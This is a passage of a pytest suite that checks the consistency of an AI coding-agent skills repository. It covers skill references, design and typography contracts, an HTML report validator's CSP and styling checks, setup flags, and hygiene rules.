    assert "missing Content-Security-Policy" in result.stdout

    open_connect = HTML_REPORT_FIXTURE.replace("connect-src 'none'", "connect-src *")
    result = _run_html_report_validator(tmp_path, open_connect)
    assert result.returncode == 1
    assert "connect-src" in result.stdout

    chart = HTML_REPORT_FIXTURE.replace(
        "script-src 'unsafe-inline'",
        "script-src 'unsafe-inline' https://cdn.jsdelivr.net",
    ).replace(
        "</body>",
        '<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js" '
        'integrity="sha384-9nhczxUqK87bcKHh20fSQcTGD4qq5GhayNYSYWqwBkINBhOfQLg/P5HG5lF1urn4" '
        'crossorigin="anonymous"></script></body>',
    )
    result = _run_html_report_validator(tmp_path, chart)
    assert result.returncode == 0, result.stdout


def test_ui_ux_family_integrity():
    """Verify the UI/UX family, its references, and its ownership boundaries."""
    family = {
        "ux-product-shaper": (
            "product-and-state-contracts.md",
            (
                "Surface Mode",
                "8-State",
                "PRODUCT.md",
                "docs/designs/",
                "YAGNI",
                "Minimalist Register",
                "NOT Building",
            ),
        ),
        "design-system": (
            "token-and-component-specs.md",
            (
                "W3C DTCG",
                "tokens.css",
                "html-report",
                "plotly-dash",
                "Monochrome",
                "1 Accent",
                "Rule of Three",
                "20-25",
            ),
        ),
        "ui-accessibility": (
            "wcag-2-2-audit.md",
            (
                "WCAG 2.2",
                "keyboard",
                "code-review",
                "debugging-and-error-recovery",
                "False Minimalism",
                "Clickability",
            ),
        ),
        "ux-critic": (
            "heuristic-critique.md",
            (
                "Nielsen",
                "squint",
                "doubt-driven-development",
                "docs/reports/",
                "Dieter Rams",
                "Subtraction",
                "THE ONE DELETION",
                "YAGNI",
            ),
        ),
    }

    for name, (ref_name, markers) in family.items():
        skill_file = SKILLS_DIR / name / "SKILL.md"
        reference = SKILLS_DIR / name / "references" / ref_name
        assert skill_file.exists(), f"Missing {name}/SKILL.md"
        assert reference.exists(), f"Missing {name}/references/{ref_name}"

        skill_text = skill_file.read_text(encoding="utf-8")
        ref_text = reference.read_text(encoding="utf-8")
        assert f"references/{ref_name}" in skill_text, (
            f"{name} does not link its reference"
        )

        for marker in markers:
            assert marker in skill_text or marker in ref_text, (
                f"Missing '{marker}' in {name}"
            )

    shaper_skill = (SKILLS_DIR / "ux-product-shaper" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    shaper_ref = (
        SKILLS_DIR
        / "ux-product-shaper"
        / "references"
        / "product-and-state-contracts.md"
    ).read_text(encoding="utf-8")
    assert "4-6" not in shaper_skill, (
        "ux-product-shaper reintroduced the 4-6 navigation cap"
    )
    assert "4 numbered items" in shaper_skill, (
        "ux-product-shaper must cap navigation at 4 items"
    )
    assert "At most 4 top-level navigation items." in shaper_ref, (
        "ux-product-shaper reference must agree on the 4-item navigation cap"
    )
    assert "2.5x-3x" in shaper_skill and "3x+" in shaper_skill, (
        "ux-product-shaper must separate page-title and KPI hero sizes"
    )
    assert "2.5x-3x" in shaper_ref, (
        "ux-product-shaper reference must mirror the hero-size rule"
    )

    ds_ref = (
        SKILLS_DIR / "design-system" / "references" / "token-and-component-specs.md"
    ).read_text(encoding="utf-8")
    assert "2 primary font families" in ds_ref, (
        "design-system reference must allow 2 primary families"
    )
    assert "monospace data face" in ds_ref, (
        "design-system reference must name the monospace data face"
    )
    assert "400/600 contrast" not in ds_ref, (
        "design-system reference still carries the old weight doctrine"
    )
    assert "editorial report roles" in ds_ref or "9 editorial" in ds_ref, (
        "design-system reference must document the editorial report roles"
    )


def test_zen_prose_budget_consistency():
    """Verify every report/UI prose budget declares 2-3 sentences and <= 60 words."""
    for path in sorted(SKILLS_DIR.rglob("*.md")):
        text = path.read_text(encoding="utf-8")
        if "2-3 sentences" not in text:
            continue
        if not any(term in text.lower() for term in ("paragraph", "prose", "wording")):
            continue
        assert "<= 60 words" in text, f"{path} does not declare the 60-word cap"
        for stale in ("40-60", "45-60", "<= 3 sentences", "<= 80 words"):
            assert stale not in text, f"{path} contains stale prose budget '{stale}'"


def test_typography_contract_consistency():
    """Verify the report typography contract is centralized and internally consistent."""
    ds_skill = (SKILLS_DIR / "design-system" / "SKILL.md").read_text(encoding="utf-8")
    ds_ref = (
        SKILLS_DIR / "design-system" / "references" / "token-and-component-specs.md"
    ).read_text(encoding="utf-8")
    hr_skill = (SKILLS_DIR / "html-report" / "SKILL.md").read_text(encoding="utf-8")
    scaffold = (
        SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    ).read_text(encoding="utf-8")

    for text, name in (
        (ds_skill, "design-system"),
        (ds_ref, "design-system reference"),
        (hr_skill, "html-report"),
    ):
        assert "60ch-70ch" in text, f"{name} does not declare the 60ch-70ch measure"
        assert "60ch-68ch" not in text, (
            f"{name} still carries the stale 60ch-68ch measure"
        )

    for minimum in ("0.9375rem", "0.75rem", "0.82rem"):
        assert minimum in hr_skill, (
            f"html-report does not declare the {minimum} minimum"
        )

    assert "font-optical-sizing" in scaffold, "Scaffold does not enable optical sizing"
    for family in (
        "Fraunces",
        "Cormorant Garamond",
        "Plus Jakarta Sans",
        "Inter",
        "JetBrains Mono",
    ):
        assert family in scaffold, f"Scaffold does not load '{family}'"

    zen_start = scaffold.index(':root[data-preset="zen-garden"] {')
    zen_block = scaffold[zen_start : scaffold.index("}", zen_start)]
    for token in (
        "--chart-ps: #9E583B",
        "--chart-prod: #5A5550",
        "--chart-old: #878079",
        "--chart-pos: #2B6648",
        "--chart-neg: #992B2B",
    ):
        assert token in zen_block, f"Zen Garden chart palette is missing '{token}'"
    assert "--chart-ps: #4A6B53" not in zen_block, (
        "Zen Garden charts must not use the moss accent"
    )
    assert "--accent: #4A6B53" in zen_block, "Zen Garden must keep moss for UI chrome"


def test_html_report_chart_interaction_contract():
    """Verify the native SVG interaction and data-label contract."""
    skill = (SKILLS_DIR / "html-report" / "SKILL.md").read_text(encoding="utf-8")
    scaffold = (
        SKILLS_DIR / "html-report" / "references" / "html-report-scaffold.md"
    ).read_text(encoding="utf-8")

    for marker in (
        "Chart Interaction Contract",
        "cross-highlight",
        "two decimals",
        'role="group"',
    ):
        assert marker in skill, f"html-report SKILL is missing '{marker}'"

    for marker in (
        "chart-tooltip",
        "data-chart-point",
        "data-label",
        'aria-hidden="true"',
        'pointer-events="none"',
        "prefers-reduced-motion",
    ):
        assert marker in scaffold, (
            f"Scaffold is missing chart interaction marker '{marker}'"
        )

    dv = (SKILLS_DIR / "data-visualization" / "SKILL.md").read_text(encoding="utf-8")
    assert "two decimals" in dv, (
        "data-visualization must require two-decimal percent labels"
    )
    assert "counts use `k`/`M`" in dv, (
        "data-visualization must require abbreviated counts"
    )

    a11y = (SKILLS_DIR / "ui-accessibility" / "SKILL.md").read_text(encoding="utf-8")
    assert "Chart marks are keyboard reachable" in a11y, (
        "ui-accessibility must gate chart keyboard access"
    )

    critic = (SKILLS_DIR / "ux-critic" / "SKILL.md").read_text(encoding="utf-8")
    assert "Chart interaction was checked" in critic, (
        "ux-critic must check chart interaction and labels"
    )


def test_numeric_contracts_are_canonical():
    """Numeric review bounds live in the kernel and skills point to it."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    assert "diff/code review `<= 2`" in rules
    assert "spec/design review `<= 3`" in rules
    assert "hard finding `> 50`" in rules

    code_minimalism = (SKILLS_DIR / "code-minimalism" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "Follow `rules/AGENTS.md` §3" in code_minimalism
    assert "> 40 LOC" not in code_minimalism

    doubt = (SKILLS_DIR / "doubt-driven-development" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "spec/design review bound in `rules/AGENTS.md` §1" in doubt
    for stale in ("three review cycles", "3 unresolved cycles", "at most three"):
        assert stale not in doubt

    spec = (SKILLS_DIR / "spec-driven-design" / "SKILL.md").read_text(encoding="utf-8")
    assert "spec/design review bound in `rules/AGENTS.md` §1" in spec
    assert "review cycles at three" not in spec

    review_ref = (
        SKILLS_DIR / "code-review" / "references" / "goldfish-code-review-lenses.md"
    ).read_text(encoding="utf-8")
    assert "diff/code review bound in `rules/AGENTS.md` §1" in review_ref
    assert "hard length threshold in `rules/AGENTS.md` §3" in review_ref
    assert "two fix-review cycles" not in review_ref
    assert "50 effective lines" not in review_ref

    simplification = (SKILLS_DIR / "code-minimalism" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "hard length threshold in `rules/AGENTS.md` §3" in simplification
    assert "<= 50 effective lines" not in simplification


def test_artifact_topic_slug_contract():
    """Artifact placeholders are slugged and contained by the kernel rule."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    assert "^[a-z0-9]+(-[a-z0-9]+)*$" in rules
    assert "stays inside" in rules

    artifact_skills = (
        "html-report",
        "technical-reporting",
        "codebase-contracts",
        "ux-critic",
        "ui-accessibility",
        "doubt-driven-development",
        "tech-research",
        "spec-driven-design",
        "ux-product-shaper",
        "design-system",
    )
    for name in artifact_skills:
        text = (SKILLS_DIR / name / "SKILL.md").read_text(encoding="utf-8")
        assert "artifact slug and containment rule in `rules/AGENTS.md` §4" in text, (
            f"{name} does not reference the artifact slug rule"
        )


def test_deprecation_probe_uses_safe_tempdir():
    """The clone probe uses mktemp, a trap, and a validated relative target."""
    reference = (
        SKILLS_DIR
        / "deprecation-migration"
        / "references"
        / "dead-code-and-untracking-audits.md"
    ).read_text(encoding="utf-8")
    assert "mktemp -d" in reference
    assert "trap 'rm -rf -- \"$probe\"' EXIT" in reference
    assert 'case "$target" in' in reference
    assert 'rm -rf -- "$probe/$target"' in reference
    assert "/tmp/clone_probe" not in reference


def test_readme_reference_counts_match_directories():
    """Numeric README reference annotations match the files on disk."""
    readme = (REPO_DIR / "README.md").read_text(encoding="utf-8")
    for references in sorted(SKILLS_DIR.glob("*/references")):
        name = references.parent.name
        actual = sum(1 for path in references.iterdir() if path.is_file())
        match = re.search(rf"{name}/ .*\(\+ (\d+) references?", readme)
        assert match, f"README is missing a numeric reference annotation for {name}"
        assert int(match.group(1)) == actual, (
            f"README annotation for {name} is {match.group(1)}, found {actual}"
        )
    assert "`AGENTS.md` §5 stub" not in readme


def test_setup_flags_and_hosts_are_documented():
    """Usage, README, and validation agree on hosts and flags."""
    setup = (REPO_DIR / "setup.sh").read_text(encoding="utf-8")
    readme = (REPO_DIR / "README.md").read_text(encoding="utf-8")
    hosts = ("portable", "antigravity", "opencode", "codex", "pi", "zed", "zcode")
    for host in hosts:
        assert host in setup, f"setup.sh does not know host {host}"
        assert host in readme, f"README does not document host {host}"
    usage = setup.split("cat <<'EOF'", 1)[1].split("\nEOF", 1)[0]
    for flag in (
        "--project",
        "--user",
        "--host",
        "--with-rust",
        "--without-rust",
        "--with-flutter",
        "--without-flutter",
        "--all",
        "--link",
        "--mirror-native",
        "--check-tools",
        "--install-tools",
        "--force",
        "--dry-run",
        "--help",
    ):
        assert flag in usage, f"setup.sh usage does not document {flag}"
    assert "eval " not in setup, "setup.sh still contains an eval helper"
    assert "maybe_remove_old_rules" not in setup, "setup.sh still contains dead helper"


def test_dispatch_contracts_include_skill_context():
    """Every Goldfish dispatch contract names the owning skill context."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    assert "Task-Skill Handoff" in rules
    assert "owning review skill or persona card" in rules

    references = (
        SKILLS_DIR
        / "spec-driven-design"
        / "references"
        / "spec-templates-and-standards.md",
        SKILLS_DIR / "code-review" / "references" / "goldfish-code-review-lenses.md",
        SKILLS_DIR
        / "doubt-driven-development"
        / "references"
        / "goldfish-review-lenses.md",
    )
    for path in references:
        content = path.read_text(encoding="utf-8")
        assert "Skill context:" in content, (
            f"{path} is missing the Skill context handoff"
        )
        assert "SKILL.md" in content, f"{path} must name the SKILL.md path"


def test_rules_file_discovery_rule_present():
    """The global rules require reading AGENTS.md and writing rules only to AGENTS.md."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    assert "Rules File Discovery" in rules, (
        "rules/AGENTS.md is missing the Rules File Discovery rule"
    )
    assert "Single Rules File" in rules, (
        "rules/AGENTS.md is missing the Single Rules File rule"
    )
    assert "repository rules file path" in rules, (
        "Context Economy must pass the rules file path to subagents"
    )


def test_cli_tool_preferences_rule_and_skills():
    """Verify CLI tool preferences in AGENTS.md, specialized skills, and install-tools.sh."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    assert "CLI Tool Preferences (Shell Execution)" in rules
    for tool in ("rg", "fd", "jq", "yq", "ast-grep", "gh"):
        assert tool in rules, f"rules/AGENTS.md missing CLI tool preference '{tool}'"

    skill_markers = {
        "codebase-minimalism": ("tokei", "ast-grep"),
        "code-minimalism": ("ast-grep",),
        "precommit-initialization": ("gitleaks", "shellcheck"),
        "python-performance": ("hyperfine",),
        "polars-duckdb": ("duckdb -c",),
        "rust-pro": ("cargo nextest",),
    }
    for skill_name, markers in skill_markers.items():
        text = (SKILLS_DIR / skill_name / "SKILL.md").read_text(encoding="utf-8")
        for marker in markers:
            assert marker in text, f"{skill_name}/SKILL.md missing '{marker}'"

    installer = REPO_DIR / "scripts" / "install-tools.sh"
    assert installer.exists(), "Missing scripts/install-tools.sh"
    assert os.access(installer, os.X_OK), "scripts/install-tools.sh must be executable"
    installer_text = installer.read_text(encoding="utf-8")
    assert "eval " not in installer_text, "scripts/install-tools.sh must not use eval"


def test_completion_contract_backup_and_navigation_invariants():
    """Verify Completion Contract, expanded Code Navigation, Backup Expiry, and OpenCode hygiene."""
    rules = RULES_FILE.read_text(encoding="utf-8")

    for header in (
        "## 1. Working Style & Communication (Always On)",
        "## 2. Project Behavior & Constraints",
        "## 3. Code Quality & Verification",
        "## 4. Safety & Workspace Hygiene",
        "## 5. Skill Dispatch Map (27 Skills Across 6 Clusters)",
    ):
        assert header in rules, f"Missing canonical section header: {header}"

    for marker in (
        "Completion Contract (Plans, Handoffs, Phases)",
        "approval of phase 0 authorizes phase N",
        "Never end a turn between phases",
        "Valid Stop Conditions",
        "MAXIMUM STEPS REACHED",
        "proceed to the next unchecked phase per **Completion Contract** below",
    ):
        assert marker in rules, (
            f"rules/AGENTS.md missing Completion Contract marker '{marker}'"
        )

    verify_skill = (SKILLS_DIR / "debugging-and-error-recovery" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "`rules/AGENTS.md` §3 Completion Contract" in verify_skill, (
        "debugging-and-error-recovery/SKILL.md must reference rules/AGENTS.md §3 Completion Contract"
    )

    for nav_marker in (
        "Index Precondition",
        "Compliance Gate",
        "exit 2",
        "Class.method",
        "engram-first",
        "bat",
        "delta",
    ):
        assert nav_marker in rules, (
            f"rules/AGENTS.md missing navigation/CLI marker '{nav_marker}'"
        )

    installer_text = (REPO_DIR / "scripts" / "install-tools.sh").read_text(
        encoding="utf-8"
    )
    assert '"bat:bat"' in installer_text
    assert '"delta:git-delta"' in installer_text

    for backup_marker in (
        "Backup Expiry & Cleanup",
        "24 hours",
        "*.bak.<8+ digits>",
        "Never match git-tracked files",
        "scripts/clean-backups.sh",
    ):
        assert backup_marker in rules, (
            f"rules/AGENTS.md missing backup expiry marker '{backup_marker}'"
        )

    code_review_skill = (SKILLS_DIR / "code-review" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "`rules/AGENTS.md` §4 Backup Expiry & Cleanup" in code_review_skill, (
        "code-review/SKILL.md must reference rules/AGENTS.md §4 Backup Expiry & Cleanup"
    )

    cleaner = REPO_DIR / "scripts" / "clean-backups.sh"
    assert cleaner.exists(), "Missing scripts/clean-backups.sh"
    assert os.access(cleaner, os.X_OK), "scripts/clean-backups.sh must be executable"
    cleaner_text = cleaner.read_text(encoding="utf-8")
    assert "eval " not in cleaner_text, "scripts/clean-backups.sh must not use eval"

    for forbidden in ("com.quy", "oc-clean-bak", "engram_callers"):
        assert forbidden not in rules, (
            f"Machine- or host-specific leak '{forbidden}' found in rules/AGENTS.md"
        )
        assert forbidden not in cleaner_text, (
            f"Machine- or host-specific leak '{forbidden}' found in scripts/clean-backups.sh"
        )


def test_brand_icon_mirror_for_host_discovery():
    """assets/icon.svg is the host discovery entry; it must mirror brand/icon.svg."""
    canonical = REPO_DIR / "assets" / "brand" / "icon.svg"
    mirror = REPO_DIR / "assets" / "icon.svg"
    assert canonical.exists(), "Missing assets/brand/icon.svg"

    # OpenCode/Rune only scans assets/icon.*, assets/app-icon.*, and logo paths.
    assert mirror.exists(), (
        "Missing assets/icon.svg: host project-icon discovery never looks inside assets/brand/"
    )
    assert mirror.read_bytes() == canonical.read_bytes(), (
        "assets/icon.svg must stay byte-identical to assets/brand/icon.svg; recopy after edits"
    )

    # Discovery skips files above 65536 bytes and renders into a 32px cover box.
    assert mirror.stat().st_size <= 65536, "Host icon discovery caps the file at 64 KiB"
    text = mirror.read_text(encoding="utf-8")
    assert 'viewBox="0 0 512 512"' in text, "Host icon must keep a square 512x512 viewBox"
    assert "<text" not in text, "Host icon must be mark-only (no wordmark) for cover cropping"


def test_gitignore_index_hygiene_and_review_invariants():
    """Verify strict .gitignore index hygiene rule and code-review/precommit integration."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    for marker in (
        "Strict .gitignore & Language-Server Index Hygiene",
        "Directory-First Pruning",
        "Preserve Pruning",
        "git ls-files -ci --exclude-standard",
        "git check-ignore",
        ".agents/",
    ):
        assert marker in rules, f"rules/AGENTS.md missing '{marker}'"

    code_review = (SKILLS_DIR / "code-review" / "SKILL.md").read_text(encoding="utf-8")
    for marker in (
        "references/repo-hygiene-audit.md",
        "Strict .gitignore & Language-Server Index Hygiene",
        "precommit-initialization",
    ):
        assert marker in code_review, f"code-review/SKILL.md missing '{marker}'"

    audit_ref = SKILLS_DIR / "code-review" / "references" / "repo-hygiene-audit.md"
    assert audit_ref.exists(), "Missing code-review/references/repo-hygiene-audit.md"
    audit_text = audit_ref.read_text(encoding="utf-8")
    for marker in (
        "git ls-files -ci --exclude-standard",
        "git check-ignore",
        "O(1)",
        ".pre-commit-config.yaml",
        "pre-push",
        "detect-private-key",
        "check-added-large-files",
        "precommit-initialization",
    ):
        assert marker in audit_text, f"repo-hygiene-audit.md missing '{marker}'"

    snapshot_ref = (
        SKILLS_DIR / "code-review" / "references" / "repo-snapshot-review.md"
    ).read_text(encoding="utf-8")
    assert "references/repo-hygiene-audit.md" in snapshot_ref

    precommit_skill = (SKILLS_DIR / "precommit-initialization" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    assert "check-added-large-files" in precommit_skill
    assert "Strict .gitignore & Language-Server Index Hygiene" in precommit_skill


def test_tech_approach_selection_gate_and_research_tracks():
    """Verify Tech & Approach Selection Gate, >= 3 options floor, and research tracks."""
    rules = RULES_FILE.read_text(encoding="utf-8")
    for marker in (
        "Tech & Approach Selection Gate",
        ">= 3",
        "Architecture Ownership",
        "never rank or pick a default",
    ):
        assert marker in rules, f"rules/AGENTS.md missing '{marker}'"

    dispatch_lines = [line for line in rules.splitlines() if "`tech-research`" in line]
    assert dispatch_lines and ">= 3" in dispatch_lines[0], (
        "rules/AGENTS.md tech-research dispatch row must mention '>= 3'"
    )

    skill_text = (SKILLS_DIR / "tech-research" / "SKILL.md").read_text(
        encoding="utf-8"
    )
    for marker in (
        "Tech",
        "Academic",
        "Hybrid",
        ">= 3",
        "Hard-Constraint",
        "reversal trigger",
        "references/context7-docs-lookup.md",
        "references/academic-literature-lookup.md",
        "Tech & Approach Selection Gate",
    ):
        assert marker in skill_text, f"tech-research/SKILL.md missing '{marker}'"

    academic_ref = (
        SKILLS_DIR / "tech-research" / "references" / "academic-literature-lookup.md"
    )
    assert academic_ref.exists(), (
        "Missing tech-research/references/academic-literature-lookup.md"
    )
    academic_text = academic_ref.read_text(encoding="utf-8")
    for marker in ("paper-search-mcp", "peer-reviewed", "preprint", "reported"):
        assert marker in academic_text, (
            f"academic-literature-lookup.md missing '{marker}'"
        )


def test_html_report_validator_rejects_ui_slop_patterns(tmp_path):
    """Mechanical slop defaults block delivery; the clean fixture still passes."""
    cases = {
        "transition: all": ".a { transition: all 200ms ease; }",
        "100vw": ".a { width: 100vw; }",
        "clipped (gradient) text": ".a { -webkit-background-clip: text; }",
        ":focus-visible removes the outline": ":focus-visible { outline: none; }",
    }
    for message, css in cases.items():
        content = HTML_REPORT_FIXTURE.replace("</style>", f"{css}\n</style>", 1)
        result = _run_html_report_validator(tmp_path, content)
        assert result.returncode == 1, (message, result.stdout)
        assert message in result.stdout, (message, result.stdout)

    placeholder = HTML_REPORT_FIXTURE.replace("<h1>Report</h1>", "<h1>Report</h1><p>Lorem ipsum</p>")
    result = _run_html_report_validator(tmp_path, placeholder)
    assert result.returncode == 1
    assert "placeholder copy detected" in result.stdout

    assert _run_html_report_validator(tmp_path, HTML_REPORT_FIXTURE).returncode == 0


def test_ui_adoption_invariants():
    """The 10-repo UI adoption stays wired: references, script, and the rules they carry."""
    def read(*parts: str) -> str:
        return SKILLS_DIR.joinpath(*parts).read_text(encoding="utf-8")

    motion = read("design-system", "references", "motion-and-interaction.md")
    for marker in ("never animate a keyboard-initiated action", "`ease-in` on UI is a defect",
                   "Never start from `scale(0)`", "Mirror Test", "Floor", "Reflex", "Finish"):
        assert marker.lower() in motion.lower(), f"motion reference missing '{marker}'"
    assert "references/motion-and-interaction.md" in read("design-system", "SKILL.md")

    resilience = read("ux-critic", "references", "resilience-and-edge-cases.md")
    for marker in ("min-width: 0", "overflow-wrap: anywhere", "Intl.PluralRules", "Never truncate"):
        assert marker in resilience, f"resilience reference missing '{marker}'"
    critic = read("ux-critic", "SKILL.md")
    assert "references/resilience-and-edge-cases.md" in critic
    assert "Conceptual" in critic and "linter or detector output" in critic
    critique = read("ux-critic", "references", "heuristic-critique.md")
    assert "Slop Layers" in critique and "Persona Red Team" in critique

    assert "scripts/check_contrast.py" in read("ui-accessibility", "SKILL.md")
    assert (SKILLS_DIR / "ui-accessibility" / "scripts" / "check_contrast.py").exists()
    assert "Right-to-Left Readiness" in read("ui-accessibility", "references", "wcag-2-2-audit.md")

    assert "[proposed]" in read("ux-product-shaper", "SKILL.md")
    assert "AI and Agent Surfaces" in read(
        "ux-product-shaper", "references", "product-and-state-contracts.md"
    )
    assert "Neutral-start comparison" in read("dashboard-design", "references", "qa.md")
    assert "Gate Tiers" in read("html-report", "references", "review-gate.md")
